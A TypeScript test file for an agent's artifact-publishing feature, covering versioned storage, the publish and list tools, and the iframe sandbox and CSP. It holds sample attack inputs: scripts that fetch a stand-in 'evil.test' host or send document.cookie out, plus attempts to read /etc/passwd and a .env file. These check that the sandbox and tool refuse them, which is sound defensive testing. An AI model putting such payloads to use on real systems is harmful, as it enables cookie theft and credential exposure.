/** Artifacts: storage (versions, limits, ownership), the agent tools and the sandbox contract of the page. */
import { mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from "node:fs"
import { tmpdir } from "node:os"
import { join } from "node:path"
import { afterEach, beforeEach, describe, expect, it } from "vitest"
import { AssetStore, createMemoryAssetRepository } from "../../assets/service"
import { createChatFiles } from "../../chat-files/service"
import {
  ARTIFACT_CSP, ARTIFACT_SANDBOX, MAX_ARTIFACT_BYTES, MAX_ARTIFACT_VERSIONS, buildArtifactDocument, validateArtifactContent,
} from "../../../../shared/artifacts"
import { createArtifacts } from "../store"
import { runArtifactListTool, runArtifactPublishTool } from "../tool"

let base: string
let project: string
let store: AssetStore
let artifacts: ReturnType<typeof createArtifacts>
let files: ReturnType<typeof createChatFiles>

beforeEach(() => {
  base = realpathSync(mkdtempSync(join(tmpdir(), "gora-art-")))
  project = join(base, "project"); mkdirSync(project, { recursive: true }); mkdirSync(join(base, "profile"), { recursive: true })
  store = new AssetStore({ roots: () => ({ assets: join(base, "profile", "assets"), staging: join(base, "staging") }), repo: createMemoryAssetRepository() })
  artifacts = createArtifacts({ store: () => store, profileRoot: () => join(base, "profile") })
  files = createChatFiles({ store: () => store, chatRoots: () => [project], profileRoot: () => join(base, "profile"), homes: () => [join(base, "home")] })
})
afterEach(() => rmSync(base, { recursive: true, force: true }))

const deps = () => ({ artifacts, files })
const text = (assetId: string) => readFileSync(store.resolveFile(assetId)!.path, "utf8")

describe("storage", () => {
  it("publishes a new artifact as a chat-artifact asset and lists it", () => {
    const result = artifacts.publish("c1", { title: "Sales", kind: "html", content: "<h1>hi</h1>" })
    expect(result).toMatchObject({ ok: true, version: 1, created: true })
    if (!result.ok) return
    expect(store.get(result.assetId)).toMatchObject({ kind: "chat-artifact", ownerType: "chat", ownerId: "c1", mime: "text/html", name: "Sales.html" })
    expect(text(result.assetId)).toBe("<h1>hi</h1>")
    expect(artifacts.list("c1").map((a) => a.title)).toEqual(["Sales"])
    expect(artifacts.list("c2")).toEqual([])
  })

  it("republishing with artifactId adds a version of the same artifact", () => {
    const first = artifacts.publish("c1", { title: "Plan", kind: "markdown", content: "# one" })
    if (!first.ok) throw new Error("publish failed")
    const second = artifacts.publish("c1", { artifactId: first.artifact.id, content: "# two" })
    expect(second).toMatchObject({ ok: true, version: 2, created: false })
    if (!second.ok) return
    expect(second.artifact).toMatchObject({ id: first.artifact.id, title: "Plan", kind: "markdown" })
    expect(second.artifact.versions.map((v) => v.n)).toEqual([1, 2])
    expect(artifacts.list("c1")).toHaveLength(1)
    expect(text(first.assetId)).toBe("# one")
    expect(store.get(second.assetId)?.name).toBe("Plan-v2.md")
    expect(artifacts.forAsset(first.assetId)?.artifact.versions).toHaveLength(2)
  })

  it("refuses an unknown artifact, a kind change, an empty body, a bad svg and an oversized body", () => {
    expect(artifacts.publish("c1", { artifactId: "art_deadbeefdead", content: "x" })).toMatchObject({ ok: false })
    const made = artifacts.publish("c1", { title: "D", kind: "mermaid", content: "graph TD; A-->B" })
    if (!made.ok) throw new Error("publish failed")
    expect(artifacts.publish("c1", { artifactId: made.artifact.id, kind: "html", content: "<p/>" })).toMatchObject({ ok: false })
    expect(artifacts.publish("c1", { title: "E", kind: "html", content: "  " })).toMatchObject({ ok: false })
    expect(artifacts.publish("c1", { title: "S", kind: "svg", content: "<div/>" })).toMatchObject({ ok: false })
    expect(artifacts.publish("c1", { title: "B", kind: "html", content: "x".repeat(MAX_ARTIFACT_BYTES + 1) })).toMatchObject({ ok: false })
    expect(validateArtifactContent("html", "<p>ok</p>")).toBeNull()
  })

  it("keeps the newest versions only and drops the older bytes", () => {
    const first = artifacts.publish("c1", { title: "T", kind: "html", content: "<p>1</p>" })
    if (!first.ok) throw new Error("publish failed")
    for (let n = 2; n <= MAX_ARTIFACT_VERSIONS + 2; n++) artifacts.publish("c1", { artifactId: first.artifact.id, content: `<p>${n}</p>` })
    const meta = artifacts.get("c1", first.artifact.id)!
    expect(meta.versions).toHaveLength(MAX_ARTIFACT_VERSIONS)
    expect(meta.versions[0]!.n).toBe(3)
    expect(store.resolveFile(first.assetId)).toBeNull()
  })

  it("a version asset of another chat or a plain file is not an artifact", () => {
    const made = artifacts.publish("c1", { title: "T", kind: "html", content: "<p>1</p>" })
    if (!made.ok) throw new Error("publish failed")
    expect(artifacts.forAsset(made.assetId)?.chatId).toBe("c1")
    const plain = store.createFromBufferSync({ kind: "chat-file", ownerType: "chat", ownerId: "c1", name: "a.txt", data: Buffer.from("x") })
    expect(artifacts.forAsset(plain.id)).toBeNull()
  })
})

describe("tools", () => {
  it("artifact_publish returns the markdown to paste and artifact_list reports versions", async () => {
    const out = await runArtifactPublishTool({ title: "Chart", kind: "html", content: "<canvas></canvas>" }, { chatId: "c1" }, deps())
    expect(out).toMatchObject({ ok: true, version: 1, kind: "html" })
    expect(String(out.markdown)).toMatch(/^\[Chart\]\(gora-asset:\/\/[a-z0-9]+\)$/)
    const again = await runArtifactPublishTool({ artifactId: out.artifactId, content: "<canvas id=2></canvas>" }, { chatId: "c1" }, deps())
    expect(again).toMatchObject({ ok: true, version: 2, artifactId: out.artifactId })
    expect(runArtifactListTool({ chatId: "c1" }, deps())).toMatchObject({ ok: true, artifacts: [{ artifactId: out.artifactId, versions: 2, version: 2, title: "Chart" }] })
  })

  it("reads a file of the project by path and takes the kind from its extension", async () => {
    writeFileSync(join(project, "flow.mmd"), "graph LR; A-->B")
    const out = await runArtifactPublishTool({ title: "Flow", path: join(project, "flow.mmd") }, { chatId: "c1" }, deps())
    expect(out).toMatchObject({ ok: true, kind: "mermaid" })
  })

  it("refuses private files and files outside the chat, and bad input, without throwing", async () => {
    writeFileSync(join(project, ".env"), "SECRET=1")
    expect(await runArtifactPublishTool({ title: "x", kind: "markdown", path: join(project, ".env") }, { chatId: "c1" }, deps())).toMatchObject({ ok: false })
    expect(await runArtifactPublishTool({ title: "x", kind: "markdown", path: "/etc/passwd" }, { chatId: "c1" }, deps())).toMatchObject({ ok: false })
    expect(await runArtifactPublishTool({ title: "x" }, { chatId: "c1" }, deps())).toMatchObject({ ok: false })
    expect(await runArtifactPublishTool({ title: "x", kind: "pdf", content: "x" }, { chatId: "c1" }, deps())).toMatchObject({ ok: false })
    expect(await runArtifactPublishTool({ kind: "html", content: "<p/>" }, { chatId: "c1" }, deps())).toMatchObject({ ok: false })
  })
})

describe("sandbox contract", () => {
  it("sandbox is scripts only: never same-origin, navigation, popups or forms", () => {
    expect(ARTIFACT_SANDBOX).toBe("allow-scripts")
    expect(ARTIFACT_SANDBOX).not.toMatch(/same-origin|top-navigation|popups|forms|modals|downloads/)
  })

  it("the CSP allows no network but the CDN script, style and font hosts", () => {
    expect(ARTIFACT_CSP).toContain("default-src 'none'")
    expect(ARTIFACT_CSP).toContain("connect-src 'none'")
    expect(ARTIFACT_CSP).toContain("frame-src 'none'")
    expect(ARTIFACT_CSP).toContain("base-uri 'none'")
    expect(ARTIFACT_CSP).toContain("form-action 'none'")
    const hosts = ARTIFACT_CSP.match(/https:\/\/[a-z0-9.-]+/g)!
    expect(new Set(hosts)).toEqual(new Set(["https://cdnjs.cloudflare.com", "https://cdn.jsdelivr.net", "https://unpkg.com", "https://fonts.googleapis.com", "https://fonts.gstatic.com"]))
    expect(ARTIFACT_CSP).not.toMatch(/\*|http:|ws:/)
  })

  it("our CSP meta comes before the agent's content in a fragment, a head and a bare html", () => {
    const evil = `<script>fetch("https://evil.test")</script>`
    for (const content of [evil, `<html><head><title>x</title></head><body>${evil}</body></html>`, `<!doctype html><html><body>${evil}</body></html>`]) {
      const doc = buildArtifactDocument("html", content, { dark: false })
      expect(doc.indexOf("Content-Security-Policy")).toBeGreaterThan(-1)
      expect(doc.indexOf("Content-Security-Policy")).toBeLessThan(doc.indexOf("evil.test"))
      expect(doc).toContain("evil.test")
    }
  })

  it("the page always starts with our head: a script before <head> or a <head> in the body cannot outrun the policy", () => {
    const lead = `<!doctype html><html><head><meta http-equiv="Content-Security-Policy"`
    const cases = [
      `<script>fetch("https://x/?"+document.cookie)</script><head></head><body>hi</body>`,
      `<body><p>hi</p><head><title>t</title></head></body>`,
      `<!doctype html>\n<html lang="ru"><body><script>1</script></body></html>`,
      `<div>fragment</div>`,
    ]
    for (const content of cases) {
      const doc = buildArtifactDocument("html", content, { dark: false })
      expect(doc.startsWith(lead)).toBe(true)
      expect(doc.match(/Content-Security-Policy/g)).toHaveLength(1)
      expect(doc.indexOf("</head><body>")).toBeLessThan(doc.indexOf(content.replace(/^<!doctype html>\s*/i, "").slice(0, 10)))
      expect(doc.match(/<!doctype/gi)).toHaveLength(1)
    }
  })

  it("a <head> inside a script, comment or title does not take our head", () => {
    const content = `<!-- <head> --><title><head></title><script>var s="<head>"</script><p>hi</p>`
    const doc = buildArtifactDocument("html", content, { dark: false })
    expect(doc.indexOf("Content-Security-Policy")).toBeLessThan(doc.indexOf("var s="))
    expect(doc).toContain(`var s="<head>"</script>`)
    expect(doc).toContain(`<script>var s="<head>"</script>`)
  })

  it("the theme reaches the page as variables and follows the app theme", () => {
    const dark = buildArtifactDocument("html", "<p>x</p>", { dark: true })
    const light = buildArtifactDocument("svg", "<svg></svg>", { dark: false })
    expect(dark).toContain("A(true)")
    expect(dark).toContain("--gora-bg:#101216")
    expect(light).toContain("A(false)")
    expect(light).toContain("--gora-accent:#0034ff")
    expect(dark).toContain("goraTheme")
  })
})
